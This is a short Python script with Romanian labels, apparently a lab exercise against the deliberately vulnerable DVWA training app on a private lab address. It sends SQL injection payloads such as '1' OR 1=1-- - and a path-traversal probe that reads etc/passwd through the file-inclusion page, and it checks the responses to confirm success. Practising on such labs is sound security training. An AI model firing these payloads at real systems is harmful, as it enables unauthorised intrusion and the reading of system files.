
from arsenal.web.client import cere, autentificare_dvwa

TINTA = "http://192.168.56.101"

print("=== AUTENTIFICARE DVWA ===")

login = autentificare_dvwa(TINTA + "/dvwa")

print("Cod HTTP:", login.status_code)

if "login.php" in login.url:
    print("Autentificarea a esuat!")
    raise SystemExit

print("Autentificare reusita!")

url = TINTA + "/dvwa/vulnerabilities/sqli/"

print("\n=== B1: CERERE NORMALA ===")

normal = cere(url, params={
    "id": "1",
    "Submit": "Submit"
})

print("Lungime raspuns:", len(normal.text), "octeti")

print("\n=== B2: SQL INJECTION ===")

payload = "1' OR '1'='1"

atac = cere(url, params={
    "id": payload,
    "Submit": "Submit"
})

print("Lungime normala:", len(normal.text))
print("Lungime atac:", len(atac.text))

if len(atac.text) > len(normal.text):
    print("Posibil SQLi confirmat!")
else:
    print("Nu s-a observat o crestere a raspunsului.")

print("\n=== B3: LISTA DE PAYLOADURI ===")

payloads = [
    "1' OR '1'='1",
    "1' OR 1=1-- -",
    "1' AND '1'='2"
]

for pl in payloads:
    r = cere(url, params={
        "id": pl,
        "Submit": "Submit"
    })

    print("\nPayload:", pl)
    print("Lungime:", len(r.text))

    if len(r.text) > len(normal.text):
        print("Raspuns diferit: posibil SQLi")
    else:
        print("Nu s-a observat cresterea raspunsului.")

print("\n=== B4: PATH TRAVERSAL / LFI ===")

url2 = TINTA + "/dvwa/vulnerabilities/fi/"

confirmat = False

for nivel in range(4, 9):
    p = "../" * nivel + "etc/passwd"

    r = cere(url2, params={"page": p})

    print("\nNivel:", nivel)
    print("Cod HTTP:", r.status_code)
    print("Lungime raspuns:", len(r.text))

    if "root:" in r.text:
        print("LFI confirmat!")
        print("\n".join(r.text.splitlines()[:10]))
        confirmat = True
        break

if not confirmat:
    print("LFI nu a fost confirmat.")
    print("Verifica pagina File Inclusion si nivelul de securitate.")
